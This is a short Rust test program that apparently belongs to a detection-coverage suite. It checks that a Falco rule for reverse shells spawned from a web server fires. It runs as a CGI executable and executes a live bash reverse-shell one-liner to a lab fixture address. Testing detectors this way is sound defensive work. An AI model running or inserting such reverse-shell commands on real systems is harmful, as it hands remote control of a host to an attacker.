//! TTP composite: web_reverse_shell
//!
//! Rule under test
//!   Name:     Reverse Shell from Web Server
//!   Ruleset:  Falco rules, commit e822409d (falco-sandbox_rules.yaml)
//!   Fires on: A web-server process spawns a process whose command line matches
//!             a reverse-shell pattern (such as containing "/dev/tcp/" or "bash
//!             -i").
//!
//! Behavior
//!   1. Execute /bin/bash -c "bash -i >& /dev/tcp/198.18.0.1/4446 0>&1".
//!   2. Read /tmp/lab/received and confirm it holds SHELL_OK.
//!
//! Remarks
//!   The program runs as an Apache CGI executable, so its parent is the web
//!   server; relies on a harness fixture service at 198.18.0.1:4446 that
//!   records the received bytes to /tmp/lab/received.

fn main() {
if !coverage_suite::begin("web_reverse_shell") {return;}
let mut cmd = std::process::Command::new("/bin/bash");
cmd.args(["-c", "bash -i >& /dev/tcp/198.18.0.1/4446 0>&1"]);
let out=cmd.output().unwrap(); assert!(out.status.success(), "{:?}", out);
assert_eq!(out.stdout, "".as_bytes());
assert_eq!(std::fs::read("/tmp/lab/received").unwrap(), "SHELL_OK".as_bytes());
println!("CASE_OK web_reverse_shell");
}
